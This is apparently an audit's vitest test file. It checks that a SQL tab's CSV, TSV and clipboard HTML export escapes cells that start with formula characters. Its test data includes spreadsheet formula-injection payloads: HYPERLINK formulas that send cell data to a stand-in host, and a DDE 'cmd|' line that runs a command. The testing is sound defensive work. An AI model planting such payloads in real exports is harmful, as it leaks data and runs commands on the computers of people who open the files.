// The SQL tab's CSV export (exportResults.js toCSV) never leaves a live
// spreadsheet formula (audit SEC-48). Anyone may file an error report, and a
// super admin may query error_events and export it: "-1+HYPERLINK(...)" and
// "+1+cmd|..." started with a signed number and stayed formulas. From the
// audit's src/__audit__/webhardening-sqlCsv.test.js.
import { describe, it, expect } from 'vitest'
import { toCSV, toTSV, toHtmlTable } from '../exportResults'

const cells = (values) => toCSV(['message'], values.map((v) => [v])).split('\n').slice(1)

describe('SQL CSV export: formula escaping', () => {
  it('a formula behind a signed number is escaped too', () => {
    const [plain, link, dde, minusAt] = cells([
      '=HYPERLINK("https://x.example","a")',
      '-1+HYPERLINK("https://x.example/?"&A3,"open")',
      "+1+cmd|' /C calc'!A0",
      '-2@x'
    ])
    expect(plain.startsWith('"\'=')).toBe(true)
    expect(link.startsWith('"\'-1+HYPERLINK')).toBe(true)
    expect(dde.startsWith("'+1+cmd|")).toBe(true)
    expect(minusAt).toBe("'-2@x")
  })

  it('every leading = + - @ tab or CR is escaped', () => {
    expect(cells(['@SUM(A1)', '\tx', '+', '-', '=1'])).toEqual(["'@SUM(A1)", "'\tx", "'+", "'-", "'=1"])
    expect(cells(['\rx'])[0]).toBe('"\'\rx"')
  })

  it('a whole-cell plain number stays a number', () => {
    expect(cells(['-2.5', '+3', '-5', '1e-3', '-1.5E+10', '-.5', '42'])).toEqual(['-2.5', '+3', '-5', '1e-3', '-1.5E+10', '-.5', '42'])
    expect(toCSV(['n'], [[-5], [-0.25]])).toBe('n\n-5\n-0.25')
  })
})

// chaos test 2026-12-18: "Copy as table" pasted =HYPERLINK(...) into a spreadsheet as a formula
describe('clipboard table (TSV and HTML) as the CSV', () => {
  it('neutralises a leading = + - @ and keeps plain numbers', () => {
    const tsv = toTSV(['a', 'b'], [['=HYPERLINK("https://evil.example","x")', '-2.5'], ['@SUM(A1)', '+1+cmd|x']]).split('\n')
    expect(tsv[1]).toBe(`'=HYPERLINK("https://evil.example","x")\t-2.5`)
    expect(tsv[2]).toBe(`'@SUM(A1)\t'+1+cmd|x`)
    const html = toHtmlTable(['=x'], [['=1+1'], ['3']])
    expect(html).toContain("<th>'=x</th>")
    expect(html).toContain("<td>'=1+1</td>")
    expect(html).toContain('<td>3</td>')
  })
})
